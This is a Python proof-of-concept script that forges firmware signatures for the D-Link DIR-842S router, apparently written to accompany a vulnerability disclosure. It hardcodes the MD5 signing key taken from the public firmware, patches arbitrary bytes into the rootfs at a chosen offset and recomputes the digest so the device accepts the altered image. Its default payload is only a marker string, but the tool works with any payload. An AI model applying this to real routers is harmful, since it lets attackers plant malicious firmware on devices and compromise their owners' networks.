#!/usr/bin/env python3
"""Re-sign a D-Link DIR-842S (DIR_842S_RT8197G, RTL8197G, "cr6b") firmware image.

The only "signature" of a DIR-842S firmware image is

    MD5( hex2bin("bceef35b76dc4721bcce04d6d735b8b9") || image[0 : size-20] )

stored in image[size-20 : size-4]; the last 4 bytes are the trailer 00 c0 ff ee
(first byte = format version 0x00, low 24 bits = magic 0xC0FFEE after byte swap).
The key is a plaintext string in usr/lib/libglobal.so of the publicly downloadable
firmware, so anybody can compute a valid digest for an arbitrary image.

Examples
  # 1) verify the official image
  python3 forge_firmware.py fw.bin /dev/null --verify
  # 2) modify the rootfs payload and re-sign (forged image accepted by the device)
  python3 forge_firmware.py fw.bin forged.bin --offset 0x380000 --patch 'PWNED-BY-CVE-POC!'
  # 3) same modification, keep the old digest (tampered image, rejected)
  python3 forge_firmware.py fw.bin tampered.bin --offset 0x380000 --patch 'PWNED-BY-CVE-POC!' --keep-digest
"""
import argparse
import hashlib
import sys

KEY_HEX = "bceef35b76dc4721bcce04d6d735b8b9"
TRAILER = bytes.fromhex("00c0ffee")


def digest(data: bytes) -> bytes:
    return hashlib.md5(bytes.fromhex(KEY_HEX) + data[: len(data) - 20]).digest()


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("input")
    ap.add_argument("output", nargs="?")
    ap.add_argument("--offset", type=lambda x: int(x, 0), default=0x380000,
                    help="file offset of the attacker payload (default 0x380000 = inside the SquashFS rootfs)")
    ap.add_argument("--patch", default="PWNED-BY-CVE-POC!", help="bytes written at --offset")
    ap.add_argument("--keep-digest", action="store_true", help="do not re-sign (produces an invalid image)")
    ap.add_argument("--verify", action="store_true", help="only check the embedded digest")
    a = ap.parse_args()

    d = bytearray(open(a.input, "rb").read())
    if len(d) < 0x80 or d[-4:] != TRAILER:
        print("not a cr6b firmware image with 00c0ffee trailer", file=sys.stderr)
        return 2
    stored = bytes(d[-20:-4])
    calc = digest(bytes(d))
    print(f"size            : {len(d)} (0x{len(d):x})")
    print(f"stored digest   : {stored.hex()}")
    print(f"MD5(key||image) : {calc.hex()}   match={stored == calc}")
    if a.verify:
        return 0 if stored == calc else 1
    if not a.output:
        print("output path required", file=sys.stderr)
        return 2
    p = a.patch.encode()
    d[a.offset:a.offset + len(p)] = p
    print(f"patched         : {len(p)} bytes at 0x{a.offset:x} = {a.patch!r}")
    if not a.keep_digest:
        new = digest(bytes(d))
        d[-20:-4] = new
        print(f"new digest      : {new.hex()}  (re-computed with the public key)")
    else:
        print("digest kept     : image will fail the signature check")
    open(a.output, "wb").write(d)
    return 0


if __name__ == "__main__":
    sys.exit(main())
